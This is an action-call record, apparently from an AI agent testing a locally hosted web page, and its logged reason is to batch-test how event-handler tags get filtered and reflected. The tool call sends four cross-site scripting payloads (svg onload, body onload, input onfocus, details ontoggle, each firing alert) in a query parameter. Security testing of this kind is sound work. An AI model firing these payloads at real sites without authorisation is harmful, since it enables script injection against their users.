# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"批量测试多种事件处理器/标签的过滤与反射情况","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":4,"fuzztag":true,"max-body-size":4096,"max-requests":4,"method":"GET","query":{"name":"{{params(payload)}}"},"url":"http://127.0.0.1:32923/page","variables":{"payload":["\u003csvg onload=alert('XSS')\u003e","\u003cbody onload=alert('XSS')\u003e","\u003cinput autofocus onfocus=alert('XSS')\u003e","\u003cdetails open ontoggle=alert('XSS')\u003e"]}},"identifier":"test_multiple_event_handlers"}
```

